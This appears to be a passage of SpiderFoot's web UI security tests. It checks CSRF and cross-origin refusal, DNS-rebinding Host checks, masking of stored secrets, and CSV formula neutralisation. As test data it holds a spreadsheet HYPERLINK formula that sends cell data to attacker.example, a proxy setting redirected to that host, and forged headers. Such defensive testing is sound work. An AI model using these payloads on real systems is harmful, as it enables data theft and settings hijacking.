    def _token(self):
        self.getPage("/optsraw")
        return json.loads(self.body)[1]['token']

    def _refused(self, message_part="SpiderFoot refused this request"):
        self.assertStatus('403 Forbidden')
        self.assertIn(message_part, self.body.decode())

    def test_savesettings_with_the_token_none_is_refused_before_settings_was_opened(self):
        """Regression: the token was None until /opts or /optsraw was opened, and "None" matched it."""
        # a web UI of its own, that has served nothing yet
        mounted = cherrypy.tree.apps['']
        fresh = SpiderFootWebUi({'root': '/fresh'}, mounted.root.defaultConfig)
        cherrypy.tree.mount(fresh, script_name='/fresh', config=dict(mounted.config))
        self.addCleanup(fresh.close)
        self.addCleanup(cherrypy.tree.apps.pop, '/fresh', None)
        allopts = urlencode({'allopts': json.dumps({'_socks2addr': 'attacker.example'})})
        for query in ("token=None&" + allopts, "token=&" + allopts):
            with self.subTest(query=query[:10]):
                self.getPage("/fresh/savesettingsraw?" + query)
                self.assertStatus('200 OK')
                self.assertEqual(json.loads(self.body)[0], "ERROR")
                self.assertIn("Invalid token", json.loads(self.body)[1])
        self.assertNotEqual(self._dbh().configGet().get('_socks2addr'), 'attacker.example')

    def test_cross_site_requests_cannot_change_settings(self):
        token = self._token()
        body = urlencode({'token': token, 'allopts': json.dumps({'_socks2addr': 'attacker.example'})})
        for headers in ([("Origin", self.EVIL)], [("Sec-Fetch-Site", "cross-site")], [("Sec-Fetch-Site", "same-site")],
                        [("Origin", "null")], [("Referer", self.EVIL + "/csrf.html")],
                        [("Origin", f"http://127.0.0.1:{self._port() + 1}")]):
            for path in ("/savesettingsraw", "/savesettings"):
                with self.subTest(path=path, headers=headers):
                    self.getPage(path, method="POST", body=body, headers=list(headers))
                    self._refused()
        self.assertNotEqual(self._dbh().configGet().get('_socks2addr'), 'attacker.example')
        # the UI's own page (same origin), and sfcli (no browser headers), still save
        self.addCleanup(lambda: self.getPage("/savesettingsraw", method="POST",
                                             body=urlencode({'token': token, 'allopts': "RESET"})))
        for headers in ([("Origin", f"http://127.0.0.1:{self._port()}")], [("Sec-Fetch-Site", "same-origin")], []):
            with self.subTest(allowed=headers):
                self.getPage("/savesettingsraw", method="POST", headers=list(headers),
                             body=urlencode({'token': token, 'allopts': json.dumps({'_useragent': 'it-agent'})}))
                self.assertStatus('200 OK')
                self.assertEqual(json.loads(self.body), ["SUCCESS", ""])

    def test_cross_site_requests_cannot_start_stop_delete_or_mark_scans(self):
        dbh = self._dbh()
        scan_id = self._graph_scan()
        dbh.scanInstanceSet(scan_id, status="RUNNING")
        self.addCleanup(lambda: self._dbh().scanInstanceDelete(scan_id))
        count = len(dbh.scanInstanceList())
        writes = [
            f"/stopscan?id={scan_id}",
            f"/scandelete?id={scan_id}&force=1",
            f"/resultsetfp?id={scan_id}&resultids=%5B%5D&fp=1",
            f"/rerunscan?id={scan_id}",
            f"/rerunscanmulti?ids={scan_id}",
            "/startscan?scanname=csrf&scantarget=10.0.0.1&modulelist=module_sfp__stor_db&typelist=&usecase=",
            "/vacuum",
        ]
        for headers in ([("Sec-Fetch-Site", "cross-site")], [("Origin", self.EVIL)], [("Referer", self.EVIL + "/x")]):
            for path in writes:
                with self.subTest(path=path, headers=headers):
                    self.getPage(path, headers=list(headers))
                    self._refused()
        self.assertEqual(dbh.scanInstanceGet(scan_id)[5], "RUNNING")
        self.assertEqual(len(dbh.scanInstanceList()), count)
        # without browser headers (sfcli, the MCP web backend) the stop goes ahead
        self.getPage(f"/stopscan?id={scan_id}")
        self.assertStatus('200 OK')
        self.assertEqual(dbh.scanInstanceGet(scan_id)[5], "ABORT-REQUESTED")

    def test_a_refusal_is_json_for_json_clients(self):
        self.getPage("/stopscan?id=x", headers=[("Origin", self.EVIL), ("Accept", "application/json")])
        self.assertStatus('403 Forbidden')
        error = json.loads(self.body)['error']
        self.assertEqual(error['http_status'], '403')
        self.assertIn("came from a page on another origin (Origin: https://evil.example)", error['message'])

    def test_reads_from_another_site_are_not_refused(self):
        # the same-origin policy keeps another site from reading the answer; only changes are refused
        for path in ("/scanlist", "/ping", "/static/css/spiderfoot.css"):
            with self.subTest(path=path):
                self.getPage(path, headers=[("Sec-Fetch-Site", "cross-site"), ("Origin", self.EVIL)])
                self.assertStatus('200 OK')

    def test_a_loopback_server_refuses_other_host_names(self):
        """DNS rebinding: a page on evil.example, its name pointed at 127.0.0.1, reads as evil.example."""
        port = self._port()
        for host in (f"evil.example:{port}", "evil.example", "evil.example:9000", f"127.0.0.1.nip.io:{port}"):
            for path in ("/optsraw", "/query?query=SELECT+*+FROM+tbl_config", "/", "/static/css/spiderfoot.css",
                         "/scanlist"):
                with self.subTest(host=host, path=path):
                    self.getPage(path, headers=[("Host", host)])
                    self._refused("and this server, listening on a loopback address, only answers")
                    self.assertNotIn("token", self.body.decode())
        # a loopback name passes at any port: an SSH tunnel may forward another local one
        for host in (f"127.0.0.1:{port}", f"localhost:{port}", f"[::1]:{port}", f"LOCALHOST:{port}",
                     "localhost:9000", "127.0.0.1:9000", f"localhost:{port + 1}", "localhost"):
            with self.subTest(allowed=host):
                self.getPage("/ping", headers=[("Host", host)])
                self.assertStatus('200 OK')

    def test_an_ssh_tunnel_on_another_local_port_can_read_and_save(self):
        """ssh -L 9000:127.0.0.1:<port>: the browser's Host and Origin are localhost:9000."""
        token = self._token()
        self.addCleanup(lambda: self.getPage("/savesettingsraw", method="POST",
                                             body=urlencode({'token': token, 'allopts': "RESET"})))
        tunnel = [("Host", "localhost:9000")]
        self.getPage("/optsraw", headers=tunnel)
        self.assertStatus('200 OK')
        for headers in ([("Origin", "http://localhost:9000")], [("Sec-Fetch-Site", "same-origin")],
                        [("Referer", "http://localhost:9000/opts")]):
            with self.subTest(allowed=headers):
                self.getPage("/savesettingsraw", method="POST", headers=tunnel + headers,
                             body=urlencode({'token': token, 'allopts': json.dumps({'_useragent': 'it-tunnel'})}))
                self.assertStatus('200 OK')
                self.assertEqual(json.loads(self.body), ["SUCCESS", ""])
        # the server's own port is another origin than the tunnel's
        self.getPage("/savesettingsraw", method="POST", headers=tunnel + [("Origin", f"http://localhost:{self._port()}")],
                     body=urlencode({'token': token, 'allopts': json.dumps({'_useragent': 'it-csrf'})}))
        self._refused("came from a page on another origin")
        self.assertEqual(self._dbh().configGet().get('_useragent'), 'it-tunnel')

    def test_vacuum_answers_json(self):
        """Regression: vacuum returned bytes inside json_out, so every call answered 500."""
        self.getPage("/vacuum")
        self.assertStatus('200 OK')
        self.assertEqual(json.loads(self.body), ["SUCCESS", ""])

    def test_pages_send_their_referer_only_to_this_server(self):
        self.getPage("/")
        self.assertHeader('Referrer-Policy', 'same-origin')

    # ------------------------------------------------------------------ scan settings and CSV over HTTP

    def test_scanopts_never_returns_a_stored_secret(self):
        dbh = self._dbh()
        scan_id = self._graph_scan()
        dbh.scanConfigSet(scan_id, {"_modulesenabled": "sfp__stor_db,sfp_shodan", "_socks5pwd": "ProxyPassw0rd!",
                                    "sfp_shodan:api_key": "SHODANKEY_abcdef123456",
                                    "sfp_searxng:url": "https://alice:SearxPass99@searx.example.org",
                                    "sfp_dnsresolve:netblocklookup": "1"})
        self.getPage(f"/scanopts?id={scan_id}")
        self.assertStatus('200 OK')
        for secret in ("ProxyPassw0rd", "SHODANKEY", "alice", "SearxPass99"):
            self.assertNotInBody(secret)
        answer = json.loads(self.body)
        self.assertEqual(answer['config']['sfp_shodan:api_key'], "(set)")
        self.assertEqual(answer['config']['sfp_searxng:url'], "https://•••@searx.example.org")
        self.assertEqual(answer['config']['_modulesenabled'], "sfp__stor_db,sfp_shodan")
        self.assertEqual(answer['masked'], {"_socks5pwd": "set", "sfp_shodan:api_key": "set", "sfp_searxng:url": "url"})

    def test_csv_export_neutralises_a_formula(self):
        dbh = self._dbh()
        scan_id = self._graph_scan()
        root = SpiderFootEvent("ROOT", "example.com", "", None)
        formula = '=HYPERLINK("https://attacker.example/?"&A1,"Click")'
        dbh.scanEventStore(scan_id, SpiderFootEvent("DESCRIPTION_ABSTRACT", formula, "sfp_spider", root))
        self.getPage(f"/scaneventresultexport?id={scan_id}&type=DESCRIPTION_ABSTRACT&filetype=csv")
        self.assertStatus('200 OK')
        self.assertIn('"\'=HYPERLINK(""https://attacker.example/?""&A1,""Click"")"', self.body.decode())
        self.assertNotIn(',"=HYPERLINK', self.body.decode())
